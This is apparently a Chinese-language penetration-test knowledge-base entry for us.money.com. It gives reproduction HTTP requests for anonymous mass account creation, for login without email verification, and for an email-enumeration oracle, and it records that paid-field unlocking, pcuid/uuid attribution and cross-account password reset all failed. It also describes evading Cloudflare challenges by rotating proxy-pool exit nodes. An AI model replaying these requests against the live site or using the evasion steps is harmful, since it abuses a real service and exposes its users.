# us.money.com 挑战站：paid / pcuid / uuid 无服务端采信 + 跨账号改密阴性

> 结论先行：**造号与登录是阳性缺陷，但"paid 免付费解锁""pcuid/uuid 跨账号归因""跨账号改密"三条升级路线在 us.money.com 上全部证否。**
> 阳性面请直接用既有条目（见下"与已有条目的关系"），本条只记录 us 主机的路由差异与三条阴性边界。

## 与已有条目的关系（先读，避免重造弹药）

| 面 | 已有条目 | 差异 |
|---|---|---|
| 挑战站匿名造号（免 CSRF/免 reCAPTCHA/不验邮箱所有权） | `element-cms-challenge-signup-no-captcha-no-email-verify-cros`（kb id 704，secure.money.com → 主站 `/user/api/signin` 换 `__mut` + VMSID） | 本条主机为 **us.money.com**，登录走 Rails 路由 `/challenges/homebuyer/challenge_sessions`，只下发 `VMSID`（Domain=.money.com），未验证 `__mut` 路径 |
| 忘记密码邮箱存在性 oracle（12B vs 37B） | `secure-money-ft-challenge-forgot-password-email-enum-oracle`（kb id 692） | 同一 Rails 应用、同一 `/ft_challenge_users/*`，本主机行为一致，**不要重测** |
| pm/is_admin/role 等权限字段注入阴性 | `element-cms-money-users-signup-login-mass-assignment-negativ`（kb id 678） | 那条覆盖权限字段；本条覆盖 **paid/pcuid/uuid** 三个业务字段 |
| 重置 token 跨账号/换绑阴性 | `money-vault-money-users-reset-token-security-negative`（kb id 751） | 本条补 us 侧 `/ft_challenge_users/reset_password` 的 49B `Invalid reset password token` 表现 |

## 前置条件

1. us.money.com 是 ConsumersAdvocate 白标 First-Time Homebuyer Challenge（Rails 风 `/challenge/<name>/*`、`/challenges/<name>/*`、`/ft_challenge_users/*`，`challenge_name=homebuyer`）。
2. 站点前置 Cloudflare：先让浏览器访问一次，从 cookie jar 取 `.money.com` 的 `cf_clearance` 随请求带上；或用代理池换出口节点绕 managed challenge（出口 IP 触发，非路径级拦截，见 kb 676）。
3. 无需任何账号/Cookie/CSRF token 即可造号。
4. 只用自建 `example.com` 一类邮箱，**不碰真实用户地址**；串行 ≥2.6s/发（造号会真实落库、找回密码会真实发信）。

## 复现矩阵

### 0) 形态确认

```http
GET https://us.money.com/challenge/homebuyer/sign-up HTTP/2
Cookie: cf_clearance=<...>
```

期望 `200` / 64789B text/html，页面含 `<input type=hidden name=paid />`、`challenge_name=homebuyer`、`with_password=true` 与表单 `authenticity_token`。
→ 证明 paid / pcuid / uuid 是**客户端可填**字段。

### 1) 造两个对照账号（A paid=true / B paid=false）

```http
POST https://us.money.com/challenge/homebuyer/sign-up?challenge_name=homebuyer HTTP/2
Cookie: cf_clearance=<...>
X-Requested-With: XMLHttpRequest
Origin: https://us.money.com
Referer: https://us.money.com/challenge/homebuyer/sign-up
Content-Type: application/x-www-form-urlencoded

challenge_name=homebuyer&with_password=true&paid=true&pcuid=PROBE-PCUID-A21834&uuid=PROBE-UUID-A21834&user[name]=ZqA21834&user[email]=zz21834a@example.com&user[password]=<PASS>&user[password_confirmation]=<PASS>
```

期望 `200` / 454B `text/javascript`：

```js
FtAmplitudeEvent.trackSignupAndIdentify({name:'ZqA21834',email:'zz21834a@example.com',...})
```

同一请求把 `paid=false`、换邮箱/name/pcuid/uuid 再发一次得到 B。
→ 证明：无 `authenticity_token`、无 reCAPTCHA、邮箱不校验所有权，仍直接建出**可登录**账号。

### 2) 登录并取会话（Rails 路由）

```http
POST https://us.money.com/challenges/homebuyer/challenge_sessions HTTP/2
Content-Type: application/x-www-form-urlencoded

user[email]=zz21834a@example.com&user[password]=<PASS>
```

期望 `200`：

```json
{"code":200,"path":"/challenge/homebuyer?...","user_type":"old","user":{"name":"ZqA21834","email":"zz21834a@example.com"}}
```

响应头 `Set-Cookie: VMSID=<...>; domain=.money.com`。
→ 账号**未验证邮箱**即可用，且会话 cookie 覆盖整个 `.money.com`。

### 3) 阴性①：paid 无内容门控回读（核心）

```http
GET https://us.money.com/challenge/homebuyer/day-5 HTTP/2
Cookie: <A(paid=true) 会话>
```
```http
GET https://us.money.com/challenge/homebuyer/day-5 HTTP/2
Cookie: <B(paid=false) 会话>
```

实测：

| 会话 | 状态 | 体积 | md5 |
|---|---|---|---|
| A paid=true | 200 | 59602B | f200bbf5… |
| B paid=false | 200 | 59601B | 77549fde… |

逐段 diff 仅 CSRF token、tracking uuid、时间戳不同；`locked/unlock/price` 计数均为 **0**。
→ **paid 未被服务端采信为内容门控**，"改 paid 免付费解锁"这条路不通。

### 4) 阴性②：pcuid / uuid 无回读面

注册请求接受 `pcuid=PROBE-PCUID-*` / `uuid=PROBE-UUID-*`，但：
- 用户资料只回 `name / email / created_at / signup_path`；
- 没有任何端点按 pcuid/uuid 回读账号归属或跨账号数据。
→ 无法用它做跨账号归因/串联，判定为"仅落库或不落库均不可观测"。

### 5) 阴性③：跨账号改密不通用

```http
POST https://us.money.com/ft_challenge_users/reset_password?challenge_name=homebuyer HTTP/2
Content-Type: application/x-www-form-urlencoded
Cookie: <A 的会话>

reset_password_token=PROBE21834TOKENAAA&user[email]=zz21834b@example.com
```

期望 `200` / 49B：

```json
{"code":404,"msg":"Invalid reset password token"}
```

→ 服务端把 token 与邮箱绑定校验，**用 A 的会话 + B 的邮箱 + 随机 token 改不了任何人**。

### 6) 顺带（不要重测）：邮箱存在性 oracle

```http
POST https://us.money.com/ft_challenge_users/send_forgot_password_email?challenge_name=homebuyer HTTP/2
Content-Type: application/x-www-form-urlencoded

user[email]=zz21834a@example.com
```

- 已注册 → `200` / **12B** `{"code":200}`（且真实发信）
- 未注册 → `200` / **37B** `{"code":404,"msg":"Incorrect email."}`

机制与 kb 692 相同，本条只作为 us 主机复现记录。

## 判据汇总

| 观察 | 结论 |
|---|---|
| sign-up 200/454B + `trackSignupAndIdentify` 回显刚填邮箱 | 匿名造号成功（阳性，同 704） |
| `challenge_sessions` 200 + `user_type:"old"` + `VMSID; Domain=.money.com` | 未验证邮箱即可登录（阳性） |
| day-5 A/B 体积差 ≤1B、diff 仅 token/uuid/时间戳、locked/unlock/price=0 | **paid 无门控 → 阴性** |
| 资料仅 `name/email/created_at/signup_path`，无 pcuid/uuid 回显端点 | **无归因面 → 阴性** |
| `reset_password` 返 49B `Invalid reset password token` | **跨账号改密 → 阴性** |
| 找回密码 12B vs 37B | 邮箱 oracle 成立（同 692） |

## 别再走的方向（省轮次）

1. 不要指望 `paid=true` 解锁付费内容 —— 服务端不读。
2. 不要用 `pcuid`/`uuid` 尝试串号或免登录归属 —— 无回读面。
3. 不要拿 A 的会话 + B 的邮箱去改密 —— token 与邮箱强绑定。
4. 不要重复验证"匿名造号/邮箱枚举" —— 直接复用 kb 704 / 692。

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + `cf-mitigated: challenge` / "Just a moment..." | 出口 IP 被 challeng，或没带 `cf_clearance` | 换代理池出口节点，或浏览器访问一次取 `.money.com` 的 `cf_clearance` |
| 422 / CSRF 报错 | 该实例恰好强校验 Rails CSRF | 先 GET 表单取 hidden `authenticity_token` 一并提交 |
| sign-up 200 但账号不能登录 | 未带 `with_password=true`，只建了无口令账号 | 补 `with_password=true` 与 `user[password]`/`user[password_confirmation]` |
| 登录 404 | 走到了 Element 的 `/user/api/signin`（那是主站路径） | us 主机用 `/challenges/homebuyer/challenge_sessions` |
| day-5 回 302/404 | 会话无效或路径名不同 | 先 `GET /challenge/homebuyer` 确认 day 页路径，再带 `VMSID` 重试 |
| 找回密码一直 37B | 邮箱确实未注册，或漏了 `challenge_name=homebuyer` | 先自建一个账号做阳性对照 |

## 影响与定级

- 阳性面：无限量匿名造号 + 未验证邮箱即可登录 + 跨 `.money.com` 会话（medium，见 704）。
- 本条阴性面本身不构成新增危害，价值在于**阻断三条错误升级路径**，防止把"改 paid/串 pcuid/跨账号改密"误报成高危。
